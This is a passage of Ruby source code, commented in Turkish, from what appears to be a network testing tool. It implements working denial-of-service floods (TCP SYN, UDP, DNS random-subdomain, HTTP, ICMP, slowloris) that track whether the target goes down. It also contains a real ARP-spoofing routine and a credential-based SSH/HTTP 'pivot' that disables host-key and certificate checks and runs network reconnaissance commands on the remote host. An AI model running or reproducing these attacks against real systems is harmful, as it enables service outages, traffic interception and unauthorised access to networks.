          st[:cancel] = true
          st[:status] = 'cancelling' if st[:tool] == 'flood'
        end
      end
      if thread && thread.alive?
        remaining = wait_sec.to_f - (flood_monotonic - started)
        thread.join(remaining) if remaining > 0
      end
      force_used = false
      if thread && thread.alive?
        FLOOD_JOBS_MUTEX.synchronize { entry[:force_cancel] = true }
        force_used = true
        thread.kill if thread.alive?
        force_deadline = flood_monotonic + FLOOD_EMERGENCY_FORCE_WAIT_SEC
        remaining = force_deadline - flood_monotonic
        thread.join(remaining) if remaining > 0 && thread.alive?
      end
      unless entry[:finalized]
        finalize_flood_job(entry[:job_id], entry[:results], entry, force_cancelled: force_used)
      end
      still_alive = !!(thread && thread.alive?)
      remaining = (!entry[:finalized] || still_alive) ? 1 : 0
      {
        status: remaining.zero? ? 'stopped' : 'stop_timeout',
        task_id: key,
        stopped: remaining.zero? ? [key] : [],
        count: alive_before && !still_alive ? 1 : 0,
        remaining: remaining,
        elapsed_sec: (flood_monotonic - started).round(3),
        simulated: false
      }
    end

    # İptal edilebilir, gerçek sayaçlı flood testi
    def self.run_flood(target, type, duration, intensity, port, job_id = nil, dns_domain: nil)
      started  = Time.now.to_f
      run_started = started
      type     = safe_text(type || 'tcp_syn', 40)
      target   = safe_text(target, 200)
      port     = port.to_i
      port     = 80 unless port.between?(1, 65_535)
      duration = [[duration.to_i, 1].max, 300].min
      intensity = [[intensity.to_i, 1].max, 10_000].min

      results = {
        job_id: job_id, task_id: job_id, target: target, type: type,
        status: 'running', packets_sent: 0, req_per_sec: 0,
        duration: duration, intensity: intensity, port: port,
        dns_domain: dns_domain,
        parameters: {
          type: type, duration: duration, intensity: intensity,
          port: port, dns_domain: dns_domain
        }.compact,
        confidence: 'unknown',
        start_time: started,
        simulated: false
      }

      entry = nil
      # entry kapatıldıktan sonra da iptal bayrakları kapanışta korunur; force-kill
      # sonrası geç dönen bir iş parçacığı flood döngüsüne devam edemez.
      cancelled = lambda do
        !!(entry && (entry[:cancel] || entry[:force_cancel])) ||
          !!(job_id && flood_job_cancelled?(job_id))
      end
      remote_ip = begin
        Resolv.getaddress(target)
      rescue
        target
      end
      worker_body = lambda do
        run_started = started
        baseline = nil
        begin
          baseline = flood_reachability(target, remote_ip, type, port, dns_domain: dns_domain, cancelled: cancelled)
          unless baseline[:cancelled]
            results[:target_reachable_before] = baseline[:reachable]
            results[:target_reachability_before] = baseline
            results[:latency_ms] = baseline[:latency_ms]
            results[:packet_loss_pct] = baseline[:loss_pct]
          end

          unless cancelled.call
            sent = 0
            last_report = 0.0
            run_started = Time.now.to_f
            results[:run_started] = run_started
            deadline = run_started + duration
            udp_sock = nil

            begin
              case type
              when 'tcp_syn'
                while Time.now.to_f < deadline && !cancelled.call
                  begin
                    sock = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
                    begin
                      sock.connect_nonblock(Socket.pack_sockaddr_in(port, remote_ip))
                    rescue Errno::EINPROGRESS, Errno::EWOULDBLOCK, Errno::EALREADY, IO::WaitWritable
                      # bağlantı sürüyor
                    rescue Errno::ECONNREFUSED, Errno::ETIMEDOUT, Errno::ENETUNREACH
                      # kapalı / filtrelenmiş
                    end
                    sent += 1
                  rescue
                    # socket hatası sayacı bozmaz
                  ensure
                    sock.close rescue nil
                  end
                  sent, last_report = report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity)
                  flood_pause(1.0 / intensity, cancelled)
                end

              when 'udp'
                udp_sock = UDPSocket.new
                data = 'X' * 1024
                while Time.now.to_f < deadline && !cancelled.call
                  begin
                    udp_sock.send(data, 0, remote_ip, port)
                    sent += 1
                  rescue
                    # gönderim hatası
                  end
                  sent, last_report = report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity)
                  flood_pause(1.0 / intensity, cancelled)
                end

              when 'dns_flood'
                domain = dns_domain.to_s.strip.downcase.sub(/\.\z/, '')
                unless domain =~ /\A[a-z0-9.-]+\.[a-z]{2,}\z/
                  results[:error] = 'dns_domain_required'
                else
                  udp_sock = UDPSocket.new
                  results[:dns_domain] = domain
                  while Time.now.to_f < deadline && !cancelled.call
                    begin
                      qname = "#{SecureRandom.hex(4)}.#{domain}"
                      packet = build_dns_query(qname, SecureRandom.random_number(65_535))
                      udp_sock.send(packet, 0, remote_ip, port)
                      sent += 1
                    rescue
                      # gönderim hatası: sayaç artırılmaz
                    end
                    sent, last_report = report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity)
                    flood_pause(1.0 / intensity, cancelled)
                  end
                end

              when 'http'
                path = '/'
                while Time.now.to_f < deadline && !cancelled.call
                  sent += 1
                  s = nil
                  begin
                    s = Socket.tcp(remote_ip, port, connect_timeout: 0.15)
                    break if cancelled.call
                    s.write("GET #{path} HTTP/1.0\r\nHost: #{target}\r\nConnection: close\r\n\r\n")
                    response = flood_read_http_response(s, 0.3, cancelled)
                    unless response.nil? || response.empty?
                      results[:responses_received] = (results[:responses_received] || 0) + 1
                    end
                  rescue
                    # bağlantı/yanıt hatası
                  ensure
                    s.close rescue nil
                  end
                  break if cancelled.call
                  sent, last_report = report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity)
                  flood_pause(1.0 / intensity, cancelled)
                end

              when 'icmp', 'ping_flood'
                # ICMP sistem pingi ile gönderilir; süreç patlamasını önlemek için en fazla 50/sn
                interval = [1.0 / intensity, 0.02].max
                while Time.now.to_f < deadline && !cancelled.call
                  _ok, was_cancelled = flood_icmp_once(target, cancelled)
                  break if was_cancelled || cancelled.call
                  sent += 1
                  sent, last_report = report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity)
                  flood_pause(interval, cancelled)
                end

              else
                results[:error] = "Unknown flood type: #{type}"
              end
            ensure
              udp_sock.close rescue nil
            end

            report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity) unless cancelled.call
          end

          if cancelled.call
            results[:status] = 'cancelled'
          elsif results[:error]
            results[:status] = 'error'
          else
            after = flood_reachability(target, remote_ip, type, port, dns_domain: dns_domain, cancelled: cancelled)
            if after[:cancelled] || cancelled.call
              results[:status] = 'cancelled'
            else
              results[:target_survived] = after[:reachable]
              results[:target_alive_after] = after[:reachable]
              results[:target_reachability_after] = after
              results[:target_dropped] = baseline[:reachable] == true && after[:reachable] == false
              results[:latency_after_ms] = after[:latency_ms]
              results[:packet_loss_after_pct] = after[:loss_pct]
              results[:status] = cancelled.call ? 'cancelled' : 'completed'
            end
          end
        rescue => e
          results[:status] = cancelled.call ? 'cancelled' : 'error'
          results[:error] = safe_text(e.message, 200)
        ensure
          finalize_flood_job(job_id, results, entry)
        end
      end

      if job_id
        FLOOD_JOBS_MUTEX.synchronize do
          entry = {
            job_id: job_id.to_s, results: results, thread: nil,
            target: target, type: type, started_at: started,
            finalized: false, cancel: false, force_cancel: false
          }
          FLOOD_JOBS[job_id.to_s] = entry
          entry[:thread] = Thread.new(&worker_body)
        end
      else
        Thread.new(&worker_body)
      end

      results
    end

    # Flood erişilebilirlik probu: HTTP/TCP/UDP/DNS için gerçek test portu ve
    # protokolü kullanılır; yalnızca ICMP flood'da ping kullanılır.
    def self.flood_reachability(target, remote_ip, type, port, dns_domain: nil, cancelled: nil)
      cancel_proc = cancelled.respond_to?(:call) ? cancelled : nil
      if ['icmp', 'ping_flood'].include?(type.to_s)
        NetworkAnalyzer::FloodReachability.probe(
          target: target, type: type, port: port, remote_ip: remote_ip,
          cancelled: cancel_proc,
          icmp_probe: -> { flood_ping_reachability_probe(target, cancel_proc) }
        )
      else
        NetworkAnalyzer::FloodReachability.probe(
          target: target, type: type, port: port, remote_ip: remote_ip,
          dns_domain: dns_domain, cancelled: cancel_proc
        )
      end
    end

    def self.flood_monotonic
      Process.clock_gettime(Process::CLOCK_MONOTONIC)
    end

    def self.flood_read_http_response(sock, timeout, cancelled, max_bytes = 256)
      buffer = ''.b
      deadline = flood_monotonic + timeout.to_f
      while buffer.bytesize < max_bytes
        return buffer if cancelled.respond_to?(:call) && cancelled.call
        remaining = deadline - flood_monotonic
        return buffer if remaining <= 0
        ready = IO.select([sock], nil, nil, [remaining, 0.02].min)
        next unless ready && !ready[0].empty?
        begin
          chunk = sock.read_nonblock(max_bytes - buffer.bytesize)
          buffer << chunk
          return buffer unless buffer.empty?
        rescue IO::WaitReadable
          next
        rescue EOFError, Errno::ECONNRESET, IOError
          return buffer
        end
      end
      buffer
    end

    def self.flood_ping_argv(target, count, timeout_sec)
      case NetworkAnalyzer::Portable.platform
      when :windows
        ['ping', '-n', count.to_s, '-w', (timeout_sec.to_f * 1000).to_i.to_s, target]
      when :macos
        ['ping', '-c', count.to_s, '-t', timeout_sec.to_s, target]
      else
        ['ping', '-c', count.to_s, '-W', timeout_sec.to_s, target]
      end
    end

    # Ping sürecini kısa aralıklarla iptal sinyali kontrol ederek çalıştırır;
    # iptalde alt süreci öldürür. Bloklayan backtick/system kullanılmaz.
    def self.flood_run_ping(argv, timeout_sec, cancelled)
      cancel_check = -> { !!(cancelled && cancelled.call) }
      return ['', false, true] if cancel_check.call
      reader, writer = IO.pipe
      pid = nil
      begin
        pid = Process.spawn(*argv, out: writer, err: writer)
      rescue
        writer.close rescue nil
        reader.close rescue nil
        return ['', false, false]
      end
      writer.close rescue nil
      out = ''.b
      finished = false
      status = nil
      cancel_hit = false
      deadline = flood_monotonic + timeout_sec.to_f
      begin
        loop do
          begin
            loop { out << reader.read_nonblock(4096) }
          rescue IO::WaitReadable, EOFError, IOError
            # henüz veri yok / kanal kapandı
          end
          done = begin
            Process.waitpid2(pid, Process::WNOHANG)
          rescue Errno::ECHILD
            :exited
          rescue
            nil
          end
          if done
            finished = true
            status = done.is_a?(Array) ? done[1] : nil
            break
          end
          if cancel_check.call
            cancel_hit = true
            break
          end
          break if flood_monotonic >= deadline
          IO.select([reader], nil, nil, 0.02)
        end
        if finished
          begin
            loop { out << reader.read_nonblock(4096) }
          rescue IO::WaitReadable, EOFError, IOError
            nil
          end
        end
      ensure
        unless finished
          if pid
            begin
              Process.kill('KILL', pid)
            rescue
              begin
                Process.kill(9, pid)
              rescue
                nil
              end
            end
            reap_deadline = flood_monotonic + 0.2
            begin
              loop do
                break if flood_monotonic >= reap_deadline
                break if Process.waitpid2(pid, Process::WNOHANG)
                sleep 0.01
              end
            rescue Errno::ECHILD
              nil
            end
          end
        end
        reader.close rescue nil
      end
      cancel_hit ||= cancel_check.call
      ok = finished && status.respond_to?(:success?) && status.success?
      [out, !!ok, cancel_hit]
    end

    def self.flood_icmp_once(target, cancelled)
      _out, ok, was_cancelled = flood_run_ping(flood_ping_argv(target, 1, 0.3), 0.8, cancelled)
      [ok, was_cancelled || (cancelled.respond_to?(:call) && cancelled.call)]
    end

    def self.flood_ping_reachability_probe(target, cancelled)
      out, ok, was_cancelled = flood_run_ping(flood_ping_argv(target, 2, 1), 2.5, cancelled)
      return { cancelled: true } if was_cancelled || (cancelled.respond_to?(:call) && cancelled.call)
      latency = out[/[=<]\s*([\d.]+)\s*ms/i, 1]&.to_f
      loss_text = out[/(\d+(?:\.\d+)?)%/, 1]
      loss = loss_text ? loss_text.to_f : (ok ? 0.0 : 100.0)
      { reachable: !!ok, latency_ms: latency, loss_pct: loss }
    end

    # Gerçek DNS A sorgusu paketi (RFC 1035). Yanıt okunmaz; yalnızca gönderilen
    # gerçek UDP paketi sayılır.
    def self.build_dns_query(domain, transaction_id)
      labels = domain.to_s.split('.').reject(&:empty?).map do |label|
        [label.bytesize].pack('C') + label
      end.join + "\x00"
      [transaction_id.to_i & 0xffff, 0x0100, 1, 0, 0, 0].pack('n6') +
        labels + [1, 1].pack('n2')
    end

    def self.report_flood(results, job_id, type, sent, deadline, run_started, last_report, intensity)
      results[:packets_sent] = sent
      now = Time.now.to_f
      if now - last_report >= 0.25 || now >= deadline
        elapsed = now - run_started
        pct = results[:duration].to_f.zero? ? 100 : [(elapsed / results[:duration] * 100).round, 100].min
        broadcast('flood_progress', {
          job_id: job_id, task_id: job_id, target: results[:target], type: type,
          sent: sent, elapsed: elapsed.round(2), duration: results[:duration],
          progress: pct, rate: elapsed.positive? ? (sent / elapsed).round : 0
        })
        rate = elapsed.positive? ? (sent / elapsed).round : 0
        results[:req_per_sec] = rate
        last_report = now
      end
      [sent, last_report]
    end

    def self.flood_pause(seconds, cancelled)
      sec = seconds.to_f
      return if sec <= 0
      deadline = flood_monotonic + sec
      loop do
        return if cancelled.respond_to?(:call) && cancelled.call
        left = deadline - flood_monotonic
        return if left <= 0
        sleep [left, 0.02].min
      end
    end

    # Sistem DNS sunucusunu platforma göre bul (Resolv varsayılanı 0.0.0.0 olabiliyor)
    def self.dns_nameserver
      path = nil
      begin
        if NetworkAnalyzer::Portable.platform == :windows
          ps = <<~PS
            $servers = Get-DnsClientServerAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.ServerAddresses.Count -gt 0 }
            if ($servers) { $servers[0].ServerAddresses[0] }
          PS
          path = File.join(Dir.tmpdir, "netanalyzer_dns_#{Process.pid}.ps1")
          File.write(path, ps)
          out = `powershell -NoProfile -ExecutionPolicy Bypass -File "#{path.tr('\\', '/')}" 2>nul`.to_s
          out.lines.map(&:strip).find { |line| line =~ /^\d+\.\d+\.\d+\.\d+$/ }
        else
          File.readlines('/etc/resolv.conf').map { |line| line[/nameserver\s+([\d.]+)/, 1] }.compact.first
        end
      rescue
        nil
      ensure
        File.delete(path) rescue nil
      end
    end

    def self.dns_enum(target)
      target = safe_text(target, 200).strip
      records = []
      is_ip = begin
        IPAddr.new(target)
        true
      rescue
        false
      end

      # 1) Sistem çözümleyicisi (en güvenilir kaynak)
      if is_ip
        begin
          name = Resolv.getname(target).to_s
          records << { type: 'PTR', value: name } unless name.empty? || name == target
        rescue
          records << { type: 'PTR', value: 'reverse lookup failed' }
        end
        records << { type: 'IP', value: target }
      else
        begin
          Resolv.getaddresses(target).each do |addr|
            type = addr.to_s.include?(':') ? 'AAAA' : 'A'
            records << { type: type, value: safe_text(addr, 80) }
          end
        rescue
          # aşağıda DNS sunucusu ile tekrar denenir
        end
      end

      # 2) Ek kayıtlar (MX/NS/TXT/CNAME) — gerçek nameserver ile
      ns = dns_nameserver
      if ns
        dns = nil
        begin
          dns = Resolv::DNS.new(nameserver: [ns], timeout: 2)
          types = if is_ip
                    { 'PTR' => Resolv::DNS::Resource::IN::PTR }
                  else
                    {
                      'A'     => Resolv::DNS::Resource::IN::A,
                      'AAAA'  => Resolv::DNS::Resource::IN::AAAA,
                      'MX'    => Resolv::DNS::Resource::IN::MX,
                      'NS'    => Resolv::DNS::Resource::IN::NS,
                      'TXT'   => Resolv::DNS::Resource::IN::TXT,
                      'CNAME' => Resolv::DNS::Resource::IN::CNAME
                    }
                  end
          types.each do |label, klass|
            dns.getresources(target, klass).each do |rr|
              value = case label
                      when 'A', 'AAAA' then rr.address.to_s
                      when 'MX'        then rr.exchange.to_s
                      when 'NS', 'CNAME', 'PTR' then rr.name.to_s
                      when 'TXT'       then rr.strings.join
                      end
              records << { type: label, value: safe_text(value, 200) }
            end
          end
        rescue
          records << { type: 'note', value: 'Ek DNS kayıtları sorgulanamadı; sistem çözümleyicisi sonuçları kullanıldı' } if records.empty?
        ensure
          dns.close rescue nil
        end
      end

      records << { type: 'note', value: 'Kayıt bulunamadı' } if records.empty?
      records.uniq
    end

    # ==========================================
    # EXPLOIT & FLOOD
    # ==========================================
    
    def self.exploit_intensity(value)
      case value.to_s.downcase
      when /high|10000/ then 10_000
      when /medium|1000/ then 1_000
      when /low|100/ then 100
      else
        [[value.to_i, 1].max, 10_000].min
      end
    end

    def self.real_arp_spoof(target, options, log, cancelled)
      capability = {
        packetfu: begin; require 'packetfu'; true; rescue LoadError; false; end,
        pcaprub: begin; require 'pcaprub'; true; rescue LoadError; false; end
      }
      unless capability[:packetfu] && capability[:pcaprub]
        note = 'Gerçek ARP spoof için packetfu + pcaprub/Npcap ve yönetici yetkisi gerekir. Bu ortamda simülasyon yapılmaz.'
        log.call(note)
        return {
          status: 'error', error: note, note: note, simulation: false,
          packets_sent: 0, capability: capability
        }
      end

      arp_text = `#{NetworkAnalyzer::Portable.arp_cmd}`.to_s
      arp_table = NetworkAnalyzer::Portable.parse_arp(arp_text).to_h
      net = discover_current_network || {}
      gateway_ip = (options[:gateway] || net[:gateway]).to_s
      local = list_interfaces.find { |i| i[:default_route] || i[:name] == net[:interface] } || list_interfaces.first || {}
      iface = local[:name].to_s
      own_mac = local[:mac].to_s
      victim_mac = arp_table[target.to_s].to_s
      gateway_mac = arp_table[gateway_ip].to_s

      missing = []
      missing << 'hedef MAC (ARP tablosunda yok)' if victim_mac.empty?
      missing << 'gateway IP' if gateway_ip.empty?
      missing << 'gateway MAC (ARP tablosunda yok)' if gateway_mac.empty?
      missing << 'yerel MAC' if own_mac.empty?
      missing << 'arayüz' if iface.empty?
      unless missing.empty?
        note = "Gerçek ARP spoof için eksik bilgi: #{missing.join(', ')}"
        log.call(note)
        return { status: 'error', error: note, note: note, simulation: false,
                 packets_sent: 0, capability: capability }
      end

      begin
        begin
          who = PacketFu::Utils.whoami?(iface: iface)
        rescue
          who = nil
        end
        own_mac = (who && who[:eth_saddr]).to_s.empty? ? own_mac : who[:eth_saddr].to_s

        build = lambda do |sender_ip, sender_mac, target_ip, target_mac|
          pkt = PacketFu::ARPPacket.new
          pkt.eth_saddr = own_mac
          pkt.eth_daddr = target_mac
          pkt.arp_opcode = 2
          pkt.arp_saddr_mac = sender_mac
          pkt.arp_saddr_ip = sender_ip
          pkt.arp_daddr_mac = target_mac
          pkt.arp_daddr_ip = target_ip
          pkt
        end

        to_victim = build.call(gateway_ip, own_mac, target, victim_mac)
        to_gateway = build.call(target, own_mac, gateway_ip, gateway_mac)
        packets = [[options[:packets].to_i, 1].max, 100].min
        sent = 0
        packets.times do
          break if cancelled.call
          to_victim.to_w(iface)
          to_gateway.to_w(iface)
          sent += 2
          sleep 0.2
        end

        note = cancelled.call ? 'İptal edildi' : 'Gerçek ARP yanıtları Npcap üzerinden gönderildi.'
        log.call(note)
        {
          status: cancelled.call ? 'cancelled' : 'completed',
          packets_sent: sent, simulation: false, note: note, capability: capability,
          victim_mac: victim_mac, gateway_ip: gateway_ip, gateway_mac: gateway_mac,
          local_mac: own_mac, interface: iface
        }
      rescue => e
        note = "Gerçek ARP gönderimi başarısız: #{safe_text(e.message, 200)}"
        log.call(note)
        { status: 'error', error: note, note: note, simulation: false,
          packets_sent: 0, capability: capability }
      end
    end

    def self.send_exploit_payload(target_ip, payload_type, options = {}, task_id = nil)
      started = Time.now.to_f
      type    = safe_text(payload_type || 'syn_flood', 40)
      port    = (options[:port] || 80).to_i
      port    = 80 unless port.between?(1, 65_535)
      count   = exploit_intensity(options[:intensity])
      total   = case type.to_sym
                when :icmp_flood     then [count, 100].min
                when :http_slowloris then [count, 20].min
                when :arp_spoof      then 0
                else count
                end

      results = {
        target: safe_text(target_ip, 200), type: type, status: 'running',
        logs: [], start_time: started, task_id: task_id,
        port: port, intensity: count, packets_sent: 0,
        connections_attempted: 0, total: total
      }

      cancelled = -> { task_id && scan_cancelled?(task_id) }
      log = ->(msg) { results[:logs] << safe_text(msg, 200) if results[:logs].length < 20 }
      pause = ->(sec) do
        next if sec.to_f <= 0
        if sec.to_f <= 0.05
          sleep sec.to_f
        else
          (sec.to_f / 0.05).floor.times do
            break if cancelled.call
            sleep 0.05
          end
        end
      end
      report = ->(sent) do
        pct = total.zero? ? 100 : [(sent.to_f / total * 100).round, 100].min
        results[:packets_sent] = sent
        results[:connections_attempted] = sent
        step = [total / 20, 1].max
        if !total.zero? && (sent % step == 0 || sent == total)
          broadcast('exploit_progress', {
            task_id: task_id, target: results[:target], type: type,
            sent: sent, total: total, progress: pct
          })
        end
      end

      remote_ip = begin
        Resolv.getaddress(results[:target])
      rescue
        results[:target]
      end

      Thread.new do
        begin
          baseline = ping_host(results[:target], 1)
          results[:target_alive_before] = baseline
          log.call("Başlangıç erişilebilirliği: #{baseline ? 'ONLINE' : 'UNREACHABLE'}")

          if cancelled.call
            results[:status] = 'cancelled'
          else
            case type.to_sym
            when :syn_flood
              log.call("SYN denemesi #{results[:target]}:#{port} (#{total} paket)")
              sent = 0
              total.times do
                break if cancelled.call
                begin
                  sock = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
                  begin
                    sock.connect_nonblock(Socket.pack_sockaddr_in(port, remote_ip))
                  rescue Errno::EINPROGRESS, Errno::EWOULDBLOCK, Errno::EALREADY, IO::WaitWritable
                    # bağlantı sürüyor
                  rescue Errno::ECONNREFUSED, Errno::ENETUNREACH, Errno::ETIMEDOUT
                    # kapalı / filtrelenmiş
                  end
                  sent += 1
                rescue
                  # hedefe ulaşılamadı
                ensure
                  sock.close rescue nil
                end
                report.call(sent)
                pause.call(0.001)
              end

            when :udp_flood
              log.call("UDP paketleri #{results[:target]}:#{port} (#{total} paket)")
              sock = UDPSocket.new
              data = 'X' * 1024
              sent = 0
              total.times do
                break if cancelled.call
                begin
                  sock.send(data, 0, remote_ip, port)
                  sent += 1
                rescue
                  # gönderim hatası
                end
                report.call(sent)
                pause.call(0.001)
              end
              sock.close rescue nil

            when :icmp_flood
              log.call("ICMP echo denemesi (#{total} paket, platform uyumlu)")
              cmd = if NetworkAnalyzer::Portable.windows?
                      "ping -n 1 -w 300 #{results[:target]} > NUL 2>&1"
                    else
                      "ping -c 1 -W 1 -s 56 #{results[:target]} > /dev/null 2>&1"
                    end
              sent = 0
              total.times do
                break if cancelled.call
                system(cmd)
                sent += 1
                report.call(sent)
                pause.call(0.005)
              end

            when :http_slowloris
              log.call("HTTP yavaş bağlantı denemesi #{results[:target]}:#{port} (#{total} bağlantı)")
              sockets = []
              sent = 0
              attempted = 0
              total.times do
                break if cancelled.call
                attempted += 1
                begin
                  s = Socket.tcp(remote_ip, port, connect_timeout: 0.15)
                  s.write("GET / HTTP/1.1\r\nHost: #{results[:target]}\r\nUser-Agent: NetAnalyzer\r\n")
                  sockets << s
                  sent += 1
                rescue
                  log.call('Bağlantı kurulamadı') if attempted == 1
                end
                report.call(sent)
                results[:connections_attempted] = attempted
                pause.call(0.01)
              end
              hold = sockets.empty? ? 1 : 5
              hold.times do
                break if cancelled.call
                pause.call(0.5)
              end
              sockets.each { |s| s.close rescue nil }

            when :arp_spoof
              arp_text = `#{NetworkAnalyzer::Portable.arp_cmd}`.to_s
              entries = NetworkAnalyzer::Portable.parse_arp(arp_text).first(10)
              results[:arp_entries] = entries.map { |ip, mac| { ip: safe_text(ip, 40), mac: safe_text(mac, 20) } }
              results.merge!(real_arp_spoof(results[:target], options, log, cancelled))

            else
              log.call("Bilinmeyen saldırı tipi: #{type}")
              results[:error] = "Unknown attack type: #{type}"
            end

            if cancelled.call
              results[:status] = 'cancelled'
            elsif results[:status] == 'error'
              # Gerçek ARP gönderimi başarısız; hata durumunu koru
            else
              results[:status] = 'completed'
              after = ping_host(results[:target], 1)
              results[:target_alive_after] = after
              results[:target_alive] = after
              results[:target_dropped] = !!(baseline && !after)
              if results[:target_dropped]
                push_alert(
                  severity: :critical,
                  title: 'Target Dropped!',
                  detail: "#{results[:target]} no longer responding after #{type}",
                  recommendation: 'Check device status'
                )
              end
            end
          end
        rescue => e
          results[:status] = cancelled.call ? 'cancelled' : 'error'
          results[:error] = safe_text(e.message, 200)
        ensure
          results[:end_time] = Time.now.to_f
          elapsed = results[:end_time] - started
          results[:duration] = elapsed.round(3)
          results[:rate] = elapsed.positive? ? (results[:packets_sent].to_f / elapsed).round : 0
          results[:note] ||= 'Sayaçlar gerçek bağlantı/gönderim denemeleridir; hedefin online kalması normaldir.'
          STATE_MUTEX.synchronize do
            STATE[:exploit_tests][results[:target]] = results
            STATE[:exploit_tests][task_id.to_s] = results if task_id
            STATE[:active_scans].delete(task_id) if task_id
            if defined?(NetworkAnalyzer::EvidenceStore)
              NetworkAnalyzer::EvidenceStore.record(
                STATE, section: 'exploit', target: results[:target],
                status: results[:status], source: 'exploit', data: results
              )
            end
          end
          if results[:status] == 'cancelled'
            broadcast('exploit_cancelled', results)
          else
            broadcast('exploit_complete', results)
          end
          broadcast('task_done', { task_id: task_id }) if task_id
        end
      end

      results
    end

    # ==========================================
    # REMOTE SCAN
    # ==========================================
    
    def self.parse_internal_network(text)
      body = text.to_s
      {
        subnets: body.scan(/\b(?:\d{1,3}\.){3}\d{1,3}\/\d{1,2}\b/).uniq.first(20),
        hosts: body.scan(/\b(?:\d{1,3}\.){3}\d{1,3}\b/).uniq.first(40)
      }
    end

    # Gerçek pivot: credentials ile SSH/HTTP Basic denemesi, başarılı olursa
    # uzak host üzerinde read-only iç ağ keşfi. Simülasyon yok.
    def self.real_pivot_discovery(remote_ip, open_ports, credentials, cancelled)
      user = safe_text((credentials['username'] || credentials['user']).to_s, 100).strip
      pass = credentials['password'].to_s
      result = {
        simulated: false, username: user, attempts: [], authenticated: [],
        discovered: { subnets: [], hosts: [] }
      }

      if user.empty?
        return result.merge(
          status: 'no_credentials',
          note: 'Pivot için kullanıcı adı/şifre girilmedi; gerçek kimlik denemesi yapılmadı.'
        )
      end

      if (open_ports || []).include?(22)
        return result.merge(status: 'cancelled', note: 'İptal edildi') if cancelled.call
        begin
          require 'net/ssh' unless defined?(Net::SSH)
          Net::SSH.start(remote_ip, user, password: pass, timeout: 5,
                         non_interactive: true, verify_host_key: :never) do |ssh|
            output = ssh.exec!('hostname; ip -brief addr 2>/dev/null || ifconfig -a 2>/dev/null; ip route 2>/dev/null || route -n 2>/dev/null').to_s
            result[:attempts] << {
              service: 'ssh', port: 22, status: 'authenticated',
              detail: safe_text(output, 1200)
            }
            result[:authenticated] << 'ssh'
            result[:discovered] = parse_internal_network(output)
          end
        rescue LoadError
          result[:attempts] << { service: 'ssh', port: 22, status: 'unavailable', detail: 'net-ssh gem yüklü değil' }
        rescue => e
          result[:attempts] << { service: 'ssh', port: 22, status: 'failed', detail: safe_text(e.message, 200) }
        end
      end

      [80, 8080, 443, 8443].each do |port|
        next unless (open_ports || []).include?(port)
        return result.merge(status: 'cancelled', note: 'İptal edildi') if cancelled.call
        scheme = [443, 8443].include?(port) ? 'https' : 'http'
        begin
          uri = URI.parse("#{scheme}://#{remote_ip}:#{port}/")
          req = Net::HTTP::Get.new(uri)
          req.basic_auth(user, pass)
          http = Net::HTTP.new(uri.host, uri.port)
          http.use_ssl = (scheme == 'https')
          http.verify_mode = OpenSSL::SSL::VERIFY_NONE if http.use_ssl?
          http.open_timeout = 3
          http.read_timeout = 3
          res = http.request(req)
          code = res.code.to_i
          result[:attempts] << {
            service: 'http_basic', port: port,
            status: code < 400 ? 'authenticated' : 'failed',
            detail: "HTTP #{code}"
          }
          result[:authenticated] << "http_basic:#{port}" if code < 400
        rescue => e
          result[:attempts] << { service: 'http_basic', port: port, status: 'failed', detail: safe_text(e.message, 200) }
        end
      end

      result[:status] = result[:authenticated].any? ? 'authenticated' : 'auth_failed'
      result[:note] = if result[:authenticated].any?
                        'Gerçek kimlik doğrulama başarılı; iç ağ bilgisi uzak host çıktısından alındı.'
                      elsif result[:attempts].empty?
                        'Kimlik denemesi için açık SSH/HTTP servisi bulunamadı; iç ağ keşfi yapılmadı.'
                      else
                        'Gerçek kimlik denemeleri yapıldı; başarılı oturum olmadığı için iç ağ keşfi yapılamadı.'
                      end
      result
    rescue => e
      result.merge(status: 'error', note: safe_text(e.message, 200))
    end

    def self.scan_remote_network(remote_ip, credentials = nil, task_id = nil, options = {})
      session_id = SecureRandom.hex(8)
      cancelled  = -> { task_id && scan_cancelled?(task_id) }
      scan_type  = safe_text((options[:type] || options['type'] || 'basic').to_s, 20)
      ports = case scan_type
              when 'full'  then [22, 80, 443, 3389, 8080, 23, 21, 445, 3306, 5432, 5900]
              when 'pivot' then [22, 80, 443, 445, 3389, 8080]
              else [22, 80, 443, 3389, 8080]
              end

      Thread.new do
        results = {
          session_id: session_id, target: remote_ip, status: 'scanning', scan_type: scan_type,
          stages: [], task_id: task_id, started_at: Time.now.iso8601
        }
        STATE_MUTEX.synchronize { STATE[:remote_sessions][session_id] = results }

        emit = lambda do |step, status, progress = nil|
          stage = results[:stages].find { |s| s[:step] == step }
          if stage
            stage[:status] = status
            stage[:progress] = progress unless progress.nil?
          else
            entry = { step: step, status: status }
            entry[:progress] = progress unless progress.nil?
            results[:stages] << entry
          end
          payload = { session: session_id, stage: step, status: status, task_id: task_id }
          payload[:progress] = progress unless progress.nil?
          broadcast('remote_stage', payload)
        end

        begin
          unless cancelled.call
            emit.call('connect', 'testing', 0)
            ping_ok = ping_host(remote_ip, 1)
            emit.call('connect', ping_ok ? 'success' : 'failed', 100)

            if ping_ok
              open_ports = []
              emit.call('port', 'scanning', 0)
              ports.each_with_index do |port, index|
                break if cancelled.call
                begin
                  sock = Socket.tcp(remote_ip, port, connect_timeout: 0.7)
                  sock.close
                  open_ports << port
                rescue
                end
                emit.call('port', 'scanning', (((index + 1).to_f / ports.length) * 100).round)
              end
              results[:open_ports] = open_ports
              emit.call('port', 'completed', 100) unless cancelled.call

              unless cancelled.call
                services = []
                if open_ports.empty?
                  emit.call('service', 'skipped', 100)
                else
                  emit.call('service', 'detecting', 0)
                  open_ports.each_with_index do |port, index|
                    break if cancelled.call
                    services << { port: port, banner: safe_text(grab_banner(remote_ip, port).to_s, 200) }
                    emit.call('service', 'detecting', (((index + 1).to_f / open_ports.length) * 100).round)
                  end
                  emit.call('service', 'completed', 100) unless cancelled.call
                end
                results[:services] = services
              end

              unless cancelled.call
                if credentials.is_a?(Hash) && !credentials.empty?
                  emit.call('internal', 'pivoting', 0)
                  internal = real_pivot_discovery(remote_ip, open_ports, credentials, cancelled)
                  results[:internal_network] = internal
                  internal_status = case internal[:status]
                                    when 'authenticated' then 'completed'
